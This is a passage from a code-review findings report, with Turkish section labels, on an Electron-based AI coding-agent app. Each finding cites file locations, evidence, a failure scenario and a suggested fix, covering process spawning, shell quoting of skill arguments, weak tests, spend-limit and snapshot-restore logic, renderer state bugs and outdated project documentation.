**Kanıt:** `const resolved = out.split(/\r?\n/)[0]?.trim() ?? null;` under the comment "`where.exe` may return multiple lines; take the first." On Windows, `where.exe` lists the bare file before its PATHEXT variants — verified here: `where.exe npm` prints `c:\program files\nodejs\npm` then `c:\program files\nodejs\npm.cmd`. The first is the bash script npm ships for Git Bash. That path is handed to `new LspClient(args[0] …)` (server-registry.ts:170) and spawned at `src/main/lsp/lsp-client.ts:234` with `spawn(this.command, this.args, {…})` — `shell:false`, and only an `'exit'` listener is registered, neve
**Nasıl patlar:** A user installs the language server the npm way — `npm i -g pyright`, which is the package's own documented install — and opens a `.py` file. `where.exe pyright-langserver` returns the extensionless shim first; `spawn` of it fails with ENOENT; the ChildProcess emits `'error'` with no listener, so it escapes as an uncaught exception into `installMainProcessHandlers`' `process.on('uncaughtException')` (crash/crash-reporter.ts:191) and is written to `crashes.jsonl` as a main-process crash. Because 
**Taslak:** Prefer an executable extension: pick the first `where.exe` line whose extension is in PATHEXT, and fall back to spawning `%ComSpec% /d /s /c <shim>` for a `.cmd`/`.bat`. Independently, attach `this.proc.on('error', …)` in `_spawn` so a spawn failure becomes a reported dead server rather than a crash report.

### Skill tool arguments explicitly allow backslashes "because this runs on Windows and these tools take paths", but the rendered command goes to `bash -c` where an unquoted backslash is an escape character — the path arrives with its separators eaten.  ·  medium / efor small
`src/main/skills/skill-tools.ts:41`
**Kanıt:** `const SAFE_VALUE = /^[\p{L}\p{N}._:/#\\\- ]*$/u;` with the comment above it: "`\\` because this runs on Windows and these tools take paths." Values are substituted RAW — `renderSkillCommand` returns `template.replace(TEMPLATE_TOKEN, … raw)` (skill-tools.ts:72) with no quoting, on the stated reasoning that "a skill should not be silently quoting model-controlled text into a shell". The rendered string is then run by `ctx.terminal.run(command, root, …)` (skill-tools.ts:120) → `TerminalManager.run` → `resolveAgentShell()`, which on Windows is `bash.exe -c` (terminal/manager.ts:1278). The shipped
**Nasıl patlar:** The model calls `design_system` with `out: "C:\Users\oguz\Desktop\proj\design"` — a spelling the prompt invites, since the system prompt prints `- Root: C:\Users\oguz\Desktop\proj`, and one SAFE_VALUE was widened to permit. bash receives `--out C:\Users\oguz\Desktop\proj\design` unquoted, strips each backslash as an escape, and hands python `C:UsersoguzDesktopprojdesign`. python creates that as a single relative directory under the workspace root and writes `tokens.css` and `SYSTEM.md` into it; 
**Taslak:** Since every value is already constrained to a set containing no quote, no `$` and no backtick, wrapping each substitution in double quotes at render time is safe and closes both this and the space-splitting hole: `template.replace(TEMPLATE_TOKEN, (_m, n) => n === 'skill_dir' ? q(skillDir) : q(value))`. Multi-value slots like `{{files}}` need their own array-join that quotes each element. Test: a value containing `C:\a\b` renders to a command bash passes through unchanged.

### No test proves that `write_to_file` hands the `outside` write scope to the permission engine — the one queue test that touches the engine stubs it to always approve  ·  high / efor small
`src/main/diff/queue.test.ts:108`
**Kanıt:** The only test in the repo that couples `DiffApprovalQueue` to a permission engine replaces the decision it is supposed to exercise:

```ts
// src/main/diff/queue.test.ts:108
const engine = { shouldAutoApproveDiff: () => true } as unknown as PermissionEngine;
q.setPermissionEngine(engine);
const result = await q.request(BASE_PAYLOAD);   // BASE_PAYLOAD has no `scope` field at all (queue.test.ts:21-26)
expect(result.decision).toBe('apply');
```

The production chain has three links and each is tested alone, never joined:
- `src/main/tools/file-ops.ts:828` — `...(target.scope !== 'inside' ? { sco
**Nasıl patlar:** Permission mode is `accept-edits`. The model calls `write_to_file` with `path: "C:\\Users\\oguz\\Desktop\\note.md"`. Delete or rename the conditional spread at file-ops.ts:828 (or drop `payload.scope` from the call at queue.ts:103) and `shouldAutoApproveDiff(undefined)` falls through to `return this.mode === 'accept-edits'` → `true`. The file is written outside the project with no overlay and no prompt, and the full test suite stays green: queue.test.ts stubs the engine, file-ops.test.ts can onl
**Taslak:** Two tests. (a) In `file-ops.test.ts`, add a `makeCtx({ outside: true })` variant whose `resolveWriteTarget` returns `{ abs, scope: 'outside' }`, run `writeToFileTool.execute`, and assert the captured `requestDiffApproval` mock was called with `expect.objectContaining({ scope: 'outside' })`. (b) In `queue.test.ts`, replace the `() => true` stub with a real `new PermissionEngine()` set to `accept-edits`, then assert `q.request({ ...BASE_PAYLOAD, scope: 'outside' })` broadcasts on `IPC.Diff.Request

### `ipc-wiring.test.ts`'s doorless check matches bare words, so six bridged capabilities with no renderer caller already slip past its exact-equality guard  ·  high / efor medium
`src/shared/ipc-wiring.test.ts:400`
**Kanıt:** `rendererCallSites()` collects every identifier in every renderer file as a bag of words — comments included:

```ts
// src/shared/ipc-wiring.test.ts:390
for (const m of src.matchAll(/\b[A-Za-z_][A-Za-z0-9_]*/g)) out.add(m[0]);
```

and the check is a bare-name lookup:

```ts
// :400-402
for (const m of members) if (!called.has(m)) doorless.push(`${ns}.${m}`);
expect(doorless.sort()).toEqual(KNOWN_DOORLESS);
```

The docstring above it claims: "What the exact-equality assertion buys is that a THIRTY-THIRD cannot join them quietly — a bridge method added without a caller fails here, in the same
**Nasıl patlar:** Add `window.api.terminal.list()` (or any bridge method whose name is a common English word — `list`, `get`, `save`, `run`, `close`, `search`, `apply`) to the preload with a main handler and no renderer call site. `rendererCallSites()` already contains that word from a hundred unrelated places, so `doorless` does not grow and the test passes. The feature ships built, typed, handled, bridged, and unreachable — which is precisely the terminal-profiles bug the test's own docstring says motivated it.
**Taslak:** Match property access instead of bare words: collect `/[.?]\s*([A-Za-z_][A-Za-z0-9_]*)\s*[(,)\]]/` plus destructuring forms (`const { X } = api.ns`), and strip comments and string literals before scanning. Re-baseline `KNOWN_DOORLESS` with the six names above added (or delete those six bridge methods), and keep a guard-on-the-guard asserting the matched set is smaller than the bag-of-words set.

### Five of the six `renderInlineMarkdown` tests assert only `toBeDefined()` on a function that structurally always returns an element  ·  medium / efor small
`src/cli/repl/Markdown.test.ts:24`
**Kanıt:** ```ts
// src/cli/repl/Markdown.test.ts:21-45
it('# heading renders as bold uppercase', () => {
  const out = renderInlineMarkdown('# title\n');
  // Fragment with at least one Text child carrying bold + uppercase.
  expect(out).toBeDefined();
});
it('renders bullets', () => { ... expect(out).toBeDefined(); });
it('code fence opens and closes', () => { ... expect(out).toBeDefined(); });
it('handles unclosed code fence without throwing', () => { ... expect(out).toBeDefined(); });
it('inline bold/italic/code coexist on one line', () => { ... expect(out).toBeDefined(); });
```

The function's sing
**Nasıl patlar:** Delete the entire `# heading` branch, the bullet branch, and the fence-handling branch from `renderInlineMarkdown` so every line falls through to the plain-text path at Markdown.ts:141-145. All six tests still pass. In the CLI REPL, every model answer renders as undifferentiated flat text: headings keep their literal `#`, bullets lose their `•`, and a code fence prints its ``` markers inline as prose.
**Taslak:** Walk the returned tree and assert on the props that carry the meaning: for `'# title'`, find a `Text` child with `bold: true` whose text is uppercased; for bullets, assert two `Box` children each containing a `Text` with `'• '`; for a closed fence, assert one `Box` with `borderStyle: 'round'` and three `Text` children coloured `cyan`; for the unclosed fence, assert the `fence-unclosed` key and that the two code lines survived.

### The CRLF edit path is only tested through re-implemented helpers — no test drives `replace_in_file` against a CRLF file, so deleting the normalise step keeps the suite green  ·  medium / efor small
`src/main/tools/eol.test.ts:79`
**Kanıt:** The block named "matching in normalised space" never calls the tool. It performs the tool's job inline and asserts on its own arithmetic:

```ts
// src/main/tools/eol.test.ts:76-90
it('finds a multi-line block that a raw CRLF buffer hides', () => {
  const search = 'const x = 1;\nconst y = 2;';
  expect(crlfFile.includes(search)).toBe(false); // the bug
  expect(normalizeEol(crlfFile).includes(search)).toBe(true); // the fix
});
it('writes the file back in its original style', () => {
  const normalised = normalizeEol(crlfFile);
  const edited = normalised.replace('const x = 1;', 'const x = 9;
**Nasıl patlar:** Delete `const current = normalizeEol(onDisk)` at file-ops.ts:955 and use `onDisk` directly. Every test in `eol.test.ts` and `search-match.test.ts` still passes — they only exercise `\n` fixtures or the helpers standalone. On a Windows checkout with `core.autocrlf=true` (this repo's own working state), a single-line SEARCH still matches because the `\r` sits past the needle, and every multi-line SEARCH silently misses — the exact selective failure recorded in the file's own header comment, which 
**Taslak:** Add one test to `file-ops.test.ts` using the existing tmpdir harness: write a file whose bytes are CRLF, `tracker.recordRead(file, crlfBytes)`, run `replaceInFileTool.execute` with a two-line LF SEARCH block, then assert `result.isError` is undefined, that the on-disk bytes still contain `\r\n`, contain no `\r\r`, and have the same `\r\n` count as before the edit.

### `registry.test.ts` has a test named for a `reviewer` mode that no longer exists, whose body is a byte-for-byte duplicate of the ask-mode test twelve lines above it  ·  medium / efor small
`src/main/tools/registry.test.ts:184`
**Kanıt:** ```ts
// src/main/tools/registry.test.ts:172-188
it('read-only mode (mcp-read) sees read MCP tools but not mutating ones', () => {
  const toolNames = names(toolsForMode(MODES.ask, mcp));
  expect(toolNames).toContain('mcp__gh__get_issue');
  expect(toolNames).not.toContain('mcp__gh__create_issue');
});
...
it('reviewer mode (read-only persona) still gets read MCP tools (was previously zero)', () => {
  const toolNames = names(toolsForMode(MODES.ask, mcp));   // <- MODES.ask, not a reviewer mode
  expect(toolNames).toContain('mcp__gh__get_issue');
  expect(toolNames).not.toContain('mcp__gh__cr
**Nasıl patlar:** Break `getMode`'s retired-id fallback so `getMode('reviewer')` returns a mode with an empty `allowed` array. A chat persisted before the mode cut reopens with zero MCP read tools — the regression the test's own name says it guards. The test passes, because it never calls `getMode` and never names a reviewer mode; it asks `MODES.ask` the same question already answered above it. Coverage reports count it as a distinct MCP-persona case; it is a no-op.
**Taslak:** Either delete the duplicate, or make it do what its name says: `names(toolsForMode(getMode('reviewer'), mcp))` and assert it contains `mcp__gh__get_issue` — which then pins the retired-id fallback against the MCP bucket filter rather than re-testing `MODES.ask`.

### `architecture-note.test.ts` greps `file-ops.ts` for substrings, so the note's error/warning logic can invert and all four tests still pass  ·  medium / efor small
`src/main/tools/architecture-note.test.ts:47`
**Kanıt:** Every assertion is a substring search over source text, never a call:

```ts
// src/main/tools/architecture-note.test.ts:42-57
const fn = SRC.slice(SRC.indexOf('function architectureNote'));
const body = fn.slice(0, fn.indexOf('\n}'));
expect(body).toContain("severity === 'error'");
expect(body).toContain("severity === 'warning'");
expect(body).toContain('v.ruleId');
expect(body).not.toMatch(/warnings\s*\.\s*map\(/);
...
it('says nothing when nothing is wrong', () => {
  expect(fn.slice(0, fn.indexOf('\n}'))).toContain("return ''");
});
```

The function is a pure `(violations) => string` at f
**Nasıl patlar:** Swap the two branches so errors are counted and warnings are enumerated — `const lines = warnings.slice(0,5).map(v => \`  - ${v.message} [${v.ruleId}]\`)` and a head that reads `ARCHITECTURE: ${errors.length} error(s)`. All four tests pass: the body still contains both `severity ===` strings, still contains `v.ruleId`, still contains `return ''`, and still has no `warnings.map(` (it is now `warnings.slice(0,5).map(`). In bypass mode — the app's default — the model is handed a wall of soft prefer
**Taslak:** Export `architectureNote` and replace the three body-grep tests with calls: `architectureNote([])` → `''`; `architectureNote([{severity:'error', message:'x', ruleId:'r1'}])` → contains `r1` and `breaks 1 rule(s)`; `architectureNote([...6 warnings])` → contains `6 architecture warning(s)` and contains none of their `ruleId`s. Keep only the `${archNote}` template scan as a source test.

### The Git Bash / WSL path translation is tested only under `it.skip` on CI's Linux runners, and its implementation early-returns off win32 so it cannot be tested there at all  ·  medium / efor small
`src/main/workspace/write-scope.test.ts:74`
**Kanıt:** ```ts
// src/main/workspace/write-scope.test.ts:73-87
describe('a path written the way the shell writes it', () => {
  const winOnly = process.platform === 'win32' ? it : it.skip;
  winOnly('reads /c/Users/... as C:\\Users\\... rather than a folder called c', () => { ... });
  winOnly('reads the WSL spelling too', () => { ... });
  winOnly('leaves a real absolute path alone', () => { ... });
```

Every CI job runs `runs-on: [self-hosted, linux]` (`.github/workflows/ci.yml:29, 74, 102`), so all three skip on every push and PR. They cannot be made to run there either, because the function refuse
**Nasıl patlar:** Tighten the MSYS regex to `/^\/([a-zA-Z])\/(.*)$/` — a plausible cleanup, since the optional tail looks redundant. `/c/Users/oguz/VellumCode/sessions/abc/index.html` still translates, but the drive-root form `/c` no longer does. CI is green on all three jobs because the tests that would catch it never ran. A stricter break — dropping the MSYS branch while keeping WSL — is also fully green on CI, and the Windows user gets "outside the project folder — this write needs your explicit approval" on e
**Taslak:** Give `fromShellPath` an explicit platform argument (`fromShellPath(raw, platform = process.platform)`) and pass it from `classifyWriteTarget`. Then drop `winOnly` and drive the three cases with `'win32'` passed in, using `path.win32.resolve` for the assertions so they hold on Linux. Alternatively add a Windows leg to the CI `unit` job — the `build` job already has a `windows-latest` matrix entry.

### `prefix-stability.test.ts` asserts a volatile heading is absent from a system prompt it never feeds that data to, so the regression its header names would pass  ·  medium / efor small
`src/main/agent/prompts/prefix-stability.test.ts:50`
**Kanıt:** The file's header states the contract: "These tests fail if anyone puts a per-turn signal back into the system prompt. That is the point." The check:

```ts
// src/main/agent/prompts/prefix-stability.test.ts:38-53
it.each([
  ['Working set', { workingSet: ['src/a.ts ← src/b.ts'] }],
  ['Running dev servers', { devServers: ['http://localhost:5173'] }],
  ...
])('keeps %s out of the cacheable half', (heading, volatile) => {
  expect(buildSystemPrompt({ ...base })).not.toContain(heading);
  expect(buildVolatileContext(volatile)).toContain(heading);
});
```

`base` is `{ mode: MODES.agent, workspa
**Nasıl patlar:** Add `workingSet?: string[]` to `BuildPromptArgs` and push `'## Working set'` plus its lines into `buildSystemPrompt` when non-empty — then wire `agent.ts` to pass it there instead of appending `buildVolatileContext` to the last message. Both assertions pass: `buildSystemPrompt({ ...base })` has no working set so renders no heading, and `buildVolatileContext` still renders one. The cacheable prefix now changes every turn, and the whole ~4,100-token system+tools block is re-evaluated on every requ
**Taslak:** Assert byte-stability against varying input rather than absence of a string: build the prompt with two different `AgentDeps`-shaped turns and `expect(a).toBe(b)`. Concretely, add a test in `agent.test.ts` that runs two turns with different working sets and asserts the `system` argument handed to the provider's `stream()` is identical across both calls — that is the invariant, and it holds no matter what `BuildPromptArgs` grows.

### One malformed line in llm-audit.jsonl makes the whole audit log read as empty, which silently switches off the spend block.  ·  high / efor small
`src/main/privacy/llm-audit-log.ts:61`
**Kanıt:** `list()` does the parse inside the try and swallows everything:
```ts
const all = raw.split('\n').filter(Boolean)
  .map((l) => migrate(JSON.parse(l) as AuditLLMRequest));
...
} catch { return []; }
```
A `SyntaxError` on ONE line discards all 10,000 records. That array is the only input to spend: `SpendManager.computeUsage()` (spend-manager.ts:103 `const records = await this.auditLog.list()`) sums `today.total` from it, `status()` compares it to `limits.dailyTokens`, and `assertNotBlocked()` (spend-manager.ts:163) throws only when `s.blocked`. `agent.ts:1525` is the sole gate: `await this.dep
**Nasıl patlar:** The app is killed (or crashes — there is a CrashReporter for exactly this) while `fs.appendFile` is mid-write, leaving a truncated final JSON line. From the next launch onward: `/pulse` reports 0 requests and $0.00, the Spend card shows 0 tokens today and this month, `dailySeries` returns all-zero buckets, and — the one that costs money — a user who set `dailyTokens: 500000` is never blocked again, because usage reads 0 forever. Nothing surfaces the parse failure; the UI is indistinguishable fro
**Taslak:** Parse per line and keep the survivors: map each line in its own try, count the rejects, and return `{records, corruptLines}` (or at minimum log a WARN and expose the count in the Pulse audit card). Reserve the empty array for ENOENT only — rethrow or flag any other read error so `computeUsage` can report "unknown" instead of zero, and so `assertNotBlocked` fails closed rather than open.

### execute_command reports a spawn failure or a signal-killed process as a successful command.  ·  high / efor small
`src/main/tools/exec.ts:292`
**Kanıt:** ```ts
if (code !== 0 && code !== null) {   // ← null falls through
  ... isError: true, errorKind: 'exit'
}
return { content: output || '(no output)' };   // no isError
```
`TerminalManager.run` produces `code: null` on three different events. Two of them are real failures:
- `terminal/manager.ts:1304-1306` — `proc.on('error', (err) => { wrappedSend(id, \`\n[spawn error: ${err.message}]\n\`); this.onSessionExit(id, null, undefined); })`. The shell binary could not be spawned at all.
- `terminal/manager.ts:1300` — `proc.on('close', (code, sig) => this.onSessionExit(id, code, sig ?? undefined))`
**Nasıl patlar:** The agent runs `npm run build` on a large repo and the OS OOM-killer SIGKILLs node. `run()` resolves `{code: null, timedOut: false}`; the tool returns the half-finished build log with no `isError`, `errorKind` unset. The model reads output that simply stops, sees a success, and writes "build passed" into `attempt_completion`. Same shape when the resolved agent shell is missing (portable Git Bash not yet installed, or removed): the tool result is the literal string `[spawn error: spawn ...bash.ex
**Taslak:** Carry the signal out of `run()` alongside the code and normalise the way the CLI does. Minimum: in `exec.ts`, treat `code === null` as an error unless `detached` or the run was aborted via `ctx.signal.aborted` — e.g. `if (code === null && !ctx.signal?.aborted) return {isError: true, errorKind: 'exit', content: 'Command was terminated without an exit code (signal \"'+signal+'\" or spawn failure).\n\n'+output}`. Have `TerminalManager.run` return `signal` so the message can name it.

### The getAllFiles cache is never invalidated by a file watcher despite two comments claiming it is, so any change made outside the write tools is invisible for 24 hours.  ·  high / efor medium
`src/main/workspace/service.ts:301`
**Kanıt:** The doc comment promises a watcher:
```ts
/** Invalidate the getAllFiles cache (e.g. called by file-watcher). */
invalidateAllFilesCache(): void { this.allFilesCache = null; }
```
and `agent/agent.ts:1424` repeats it: `// Workspace map — getAllFiles is cached (24h + watcher invalidation), so this is a pure-CPU summarise on all but the first turn.` The TTL is `CACHE_TTL_MS = 24 * 60 * 60 * 1000` (service.ts:299). A repo-wide grep for `invalidateAllFilesCache` returns only the service's own FS mutators and `snapshots/store.ts:255` — neither `agent/file-watcher.ts` nor `index/index-watcher.ts` (b
**Nasıl patlar:** The agent runs `git checkout feature-x` through `execute_command` — which CLAUDE.md names as the deliberate replacement for every removed git wrapper. Forty files arrive on disk. `search_files` for a symbol that lives in them returns `matches: []` with `filesSkipped: 0` and `filesEligible` counting only the old tree, so the model is told, definitively, that the repository does not contain it; the same call on the previous branch had worked. Meanwhile the system-prompt file map still lists files 
**Taslak:** Either wire the existing chokidar watcher (`index/index-watcher.ts`, which already watches the root) to call `workspace.invalidateAllFilesCache()` on add/unlink/addDir/unlinkDir, or drop the TTL to something honest (30-60 s) and invalidate unconditionally after every `execute_command` that exits. Also fix the two comments so they stop asserting a guarantee that does not exist.

### Spend in USD counts every model missing from the price table as costing exactly zero and presents the sum as the total.  ·  medium / efor small
`src/main/spend/spend-manager.ts:138`
**Kanıt:** ```ts
private estimateUsd(r: AuditLLMRequest): number {
  const price = this.limits.priceTable?.[r.model];
  if (!price) return 0;
```
and the aggregate is published whenever the table merely EXISTS, not when it covers the traffic (spend-manager.ts:129-131):
```ts
if (this.limits.priceTable) {
  usage.todayUsd = Math.round(todayUsd * 100) / 100;
  usage.monthUsd = Math.round(monthUsd * 100) / 100;
}
```
`breakdownByModel` in the same file gets this right — line 197 `if (price) { row.usd = ... }` leaves `usd` undefined for an unpriced model — and `pulse/aggregator.ts:275` carries a comment sayi
**Nasıl patlar:** A user prices the two Anthropic models they tried once, then does all their actual work on Ollama Cloud and OpenRouter (the repo's own memory records 500 requests at 100% those two, 0% Anthropic). `priceTable` is truthy, so `usage.todayUsd` is computed — and every one of those requests contributes 0. The Pulse card and `/pulse` print "$0.00 today" at 28px after a day of real spending, which is precisely the bug the `?? 0` comment says was fixed.
**Taslak:** Make `estimateUsd` return `number | undefined` and track priced vs unpriced token totals separately. Publish `todayUsd` only when every record in the window was priced; otherwise return it alongside an `unpricedTokens` count so the card can render "$1.20 + 340k unpriced" instead of a number that quietly means "partial".

### A file that cannot be read at snapshot time is dropped from the manifest without a trace, and the next restore deletes it.  ·  medium / efor small
`src/main/snapshots/store.ts:144`
**Kanıt:** Capture skips silently:
```ts
for (const entry of files) {
  let content: Buffer;
  try { content = await fs.readFile(path.join(root, entry.path)); }
  catch { continue; }   // ← no counter, no log, no field on Snapshot
```
Restore then treats "not in the manifest" as "did not exist" (store.ts:242-251):
```ts
for (const relPath of currentPaths) {
  if (!Object.prototype.hasOwnProperty.call(snapshot.manifest, relPath)) {
    await fs.rm(absPath, { force: true });
    deleted++;
```
The function already returns `{restored, deleted, missing}` and `missing` exists precisely to report a blob that c
**Nasıl patlar:** On Windows (the primary platform here) a file is held open with an exclusive share by another process at the moment `capture` runs — a SQLite `.db` the app under development has open, a log a running dev server is writing, an antivirus scan. `readFile` throws EBUSY, the file is skipped. The file is still on disk and still listed by `getAllFiles`. The user later hits Esc-Esc or the turn card's Undo; `restore` finds it in `currentPaths`, does not find it in the manifest, and deletes it. It is coun
**Taslak:** Record the skipped paths on the snapshot (a `skipped: string[]` beside `manifest`) and exclude them from the delete sweep in `restore`. Surface a non-zero skip count the way `missing` is surfaced, so a snapshot that could not see the whole tree says so instead of quietly being treated as complete.

### Git.GetDiff swallows every git failure and returns an empty string, so the Changes panel and the review overlay show nothing to review.  ·  medium / efor small
`src/main/ipc/git.ts:248`
**Kanıt:** ```ts
  return await git.diff(hasHead ? ['HEAD'] : []);
} catch (err) {
  logger.warn('GetDiff failed:', err);
  return '';
}
```
The `return ''` above it (git.ts:228) is deliberate and documented — "No folder, or a folder that is not a repository … is a normal state — not an error" — but this second one covers a real `git diff` failure with the same value. The renderer cannot tell them apart: `ChangesPanel.tsx:811` does `const fromDiff = parseDiff(raw)` and only untracked files come from the poller (`:813`), so a failed diff erases every MODIFIED tracked file from the list while `changeCount 
**Nasıl patlar:** The agent is driving git through `execute_command` (the designed path since the git wrappers were removed) and holds `.git/index.lock` during a commit; the panel's own `git add -N -- .` / `git diff` races it and `git diff` fails with "Unable to create '.git/index.lock': File exists". `GetDiff` returns ''. The header says "7 changes", the list under it shows only untracked files, and Review Changes opens on nothing. The user sees no modified files, concludes the turn wrote nothing, and commits or
**Taslak:** Distinguish the two: keep `return ''` for "no root / not a repo", and let a genuine `git diff` failure reject so the renderer's existing `toast.error(unwrapIpcError(err))` path fires — or return a tagged result `{diff: string} | {error: string}` and render an explicit failure state instead of reusing the clean-tree one.

### Undo is keyed by chat id but the snapshot is restored into whatever workspace root is currently bound, so an undo after switching folders overwrites and deletes files in the wrong repository.  ·  high / efor medium
`src/renderer/src/App.tsx:328`
**Kanıt:** The double-Esc rewind, `/undo` and the turn card's Undo all go through the same call, keyed on the conversation alone:

```ts
// App.tsx:328
void undoOnce(activeChatId)
```
```ts
// TurnFilesCard.tsx:50,54
const chatId = useChatSessions.getState().activeChatId;
const r = await undoOnce(chatId);
```
`lib/undo-redo.ts` never looks at the workspace — `undoOnce` reads `window.api.snapshots.list(chatId)` and calls `window.api.snapshots.restore(target.id)` (undo-redo.ts:64). `ipc/snapshots.ts:36-41` forwards it with no check. Main then resolves every path against the CURRENT root:

```ts
// src/main
**Nasıl patlar:** Chat A is open on project A (the agent has written files there, so per-turn snapshots exist). Press Ctrl+Shift+W and pick project B — the root moves, `activeChatId` stays on chat A, and the transcript on screen is still chat A's. Now press Esc twice (or click Undo on a turn card, or type `/undo`). `undoOnce('chatA')` captures project B's tree, then restores chat A's snapshot with `root = projectB`: every file in chat A's manifest is written into project B's tree, and every tracked file in projec
**Taslak:** Record the root (or the chat's `workspaceId`) on the snapshot at capture time and have `SnapshotStore.restore` refuse — with a named error — when it does not match `this.workspaceRoot`. Cheaper interim guard: in `undoOnce`/`redoOnce`, compare the active chat's `workspaceId` against the bound root's and return a `wrong-workspace` result the callers already know how to toast.

### "New agent" sets activeChatId to null while the previous turn is still streaming, and the cross-session guard is written `if (activeId && …)`, so the old chat's stream renders inside the brand-new empty transcript.  ·  high / efor small
`src/renderer/src/App.tsx:497`
**Kanıt:** The guard treats "no active chat" as "every event is mine":

```ts
// App.tsx:496-497
const activeId = useChatSessions.getState().activeChatId;
if (activeId && msg.chatId !== activeId) {
  // …sidebar dot / liveTail only…
  return;
}
```
With `activeId === null` the early return never fires and execution reaches `applyAgentEvent(e)` (App.tsx:523) and `queueDelta(e)` for every delta. New-chat is exactly that state:

```ts
// HubSidebar.tsx:208-215
const handleNewChat = useCallback(() => {
  void window.api?.workspace?.closeRoot?.().catch(() => {});
  setWorkspaceRoot(null);
  setActiveProjectId
**Nasıl patlar:** Send a long task in chat A. While it is still streaming, click "New agent" in the sidebar. The transcript clears, then chat A's text deltas, tool cards and turn rows start appearing in the empty new chat — a conversation the user has not typed into yet, showing work about a project that was just unbound (`setWorkspaceRoot(null)` ran). When the new chat's first message finally creates its session, those foreign turns are already in `useChat.turns` above it.
**Taslak:** Make the guard `if (msg.chatId !== activeId)` — a stamped event whose chat is not the active one is never the visible timeline's, and a null active chat owns nothing. Keep the unstamped-legacy path separate (`if (msg.chatId)` already brackets it).

### loadTurns resets `busy` and nothing else, so the steering-queue count and the armed `/plan` flag — both properties of one conversation — carry into the next one.  ·  medium / efor small
`src/renderer/src/stores/chat.ts:470`
**Kanıt:** The session-switch entry point re-seeds exactly one conversation-scoped field:

```ts
// chat.ts:467-471
// busy resets on session load: with parallel sessions, switching away from
// a running chat must not leave the incoming (idle) chat's composer locked.
// Returning to the running chat re-arms busy via its synthetic turn-started.
loadTurns: (turns, toolCalls) =>
  set((s) => ({ turns, toolCalls, busy: false, contextEpoch: s.contextEpoch + 1 })),
```
`queuedSteering` and `planFirst` live in the same store and describe the same thing — the conversation — and neither is touched here or in `re
**Nasıl patlar:** Chat A is running; type two follow-ups — they queue and the composer shows "2 queued". Click chat B in the sidebar. Chat B's composer still reads "2 queued" although nothing is queued there, and the counter never clears, because chat A's `user-injected` events are routed to the sidebar path and returned before `applyAgentEvent`. Separately: type `/plan` in chat A, change your mind, open chat B and send a normal message — it is silently wrapped by `planFirstPrompt`, so chat B answers with a plan-
**Taslak:** Add `queuedSteering: 0, planFirst: false` to the `loadTurns` (and `resetChat`) reset, beside `busy` — they are the same category the comment above the line already describes.

### DiagChip and TurnCheckChip reset only on an idle→busy edge, so a previous chat's or previous project's failures stay under the composer and their one-click "fix these" prompt is sent to the wrong agent.  ·  medium / efor small
`src/renderer/src/components/chat/ComposerStatusLine.tsx:46`
**Kanıt:** Both chips accumulate from a main-process broadcast and clear on one trigger only:

```tsx
// ComposerStatusLine.tsx:45-49  (DiagChip)
// New user turn (idle → busy) starts a fresh slate.
useEffect(() => {
  if (!prevBusyRef.current && busy) setByFile({});
  prevBusyRef.current = busy;
}, [busy]);
```
```tsx
// ComposerStatusLine.tsx:118-121  (TurnCheckChip) — same shape, same single trigger
```
Neither subscribes to `workspaceRoot` or `activeChatId`. `MissingServerChip`, forty lines below in the same file, gets it right and states the rule:

```tsx
// ComposerStatusLine.tsx:186-188
// The hin
**Nasıl patlar:** The agent's last edit in project A introduces 3 TypeScript errors in `src/main/agent/agent.ts`; the chip reads "3 ts". Open project B from the sidebar. The chip still reads "3 ts". Click it and the composer is filled with "Fix the 3 TypeScript error(s) your last edits introduced: src/main/agent/agent.ts: L120: …" and sent to project B's agent, which goes hunting for a path that does not exist in that tree. The same happens on a plain chat switch within one repo, where the message falsely attribu
**Taslak:** Give both chips the `useEffect(() => { setByFile({}); }, [workspaceRoot])` / `[activeChatId]` clears that `MissingServerChip` already has — the finding belongs to the turn that produced it, and both of those keys end that turn's claim.

### MentionDropdown caches the workspace dependency list for the lifetime of the window, so `@docs` in a second project autocompletes the first project's packages.  ·  medium / efor small
`src/renderer/src/components/MentionDropdown.tsx:188`
**Kanıt:** ```tsx
// MentionDropdown.tsx:187-194
const [dependencies, setDependencies] = useState<string[]>([]);
useEffect(() => {
  if (!open || docsPartial === null || dependencies.length > 0) return;
  void window.api.workspace
    .dependencies()
    .then(setDependencies)
    .catch(() => setDependencies([]));
}, [open, docsPartial, dependencies.length]);
```
`dependencies.length > 0` makes the fetch strictly once-ever, and `workspaceRoot` is in neither the guard nor the deps. The component is not unmounted between workspaces — `ChatInput.tsx:1418` renders `<MentionDropdown open={mentionOpen} … />` 
**Nasıl patlar:** Open a Next.js repo, type `@docs re` once — the list is fetched and pinned. Switch to a Python or Go repo in the same session and type `@docs re`: the dropdown still offers `react`, `react-dom`, `redux` from the first repo. Accepting one inserts an `@docs react` mention that expands against a project with no such dependency, so the turn spends a round trip on documentation for a package the tree does not contain.
**Taslak:** Drop the `dependencies.length > 0` guard and key the effect on the bound root: `const workspaceRoot = useChat((s) => s.workspaceRoot)` in the deps, plus `setDependencies([])` when it changes — the same refetch-on-open rule `allFiles` already follows.

### CLAUDE.md states three times that preload↔renderer API drift cannot be type-checked, but a compile-time contract guard exists, runs in CI, and is red right now.  ·  high / efor small
`CLAUDE.md:71`
**Kanıt:** CLAUDE.md says it at three separate places:
- :71 `unless you update both.** Type-check won't catch it.`
- :520 `type-check passes but the call breaks at runtime. **Always update both.**`
- :601 `All four — type-check won't catch\n  missing ones.`

The guard exists and is tracked in HEAD — `src/api-contract.ts:17-27`:
```ts
import type { VellumCodeApi as PreloadApi } from './preload/index';
import type { VellumCodeApi as HostApi } from './renderer/src/lib/host';
type _HostIsSubsetOfPreload = Assert<HostApi extends PreloadApi ? true : false>;
type _PreloadIsSubsetOfHost = Assert<PreloadApi exte
**Nasıl patlar:** A session adds or changes a `window.api.*` method, follows CLAUDE.md's four-edit checklist, reads "type-check won't catch missing ones", and therefore runs only `npm run typecheck` (which CLAUDE.md:28 calls "authoritative correctness check") — it passes, because neither tsconfig.node.json nor tsconfig.web.json has both sides in scope. The session ships. CI then fails at ci.yml:48 on a check the guide never told it existed. That is the state of HEAD today: `npm run check:contract` is red on `proj
**Taslak:** Replace the three "type-check won't catch it" claims with "`npm run check:contract` (tsconfig.contract.json → src/api-contract.ts) compares the two shapes; CI gates on it", and add `check:contract` to the Commands table. Separately, fix the live failure by widening the preload annotation to `Promise<Project | null>` to match what `ipc/projects.ts:113` actually returns.

### CLAUDE.md describes 13 agent modes; the code has three, and nine of the names it lists no longer exist as ModeIds.  ·  high / efor small
`CLAUDE.md:99`
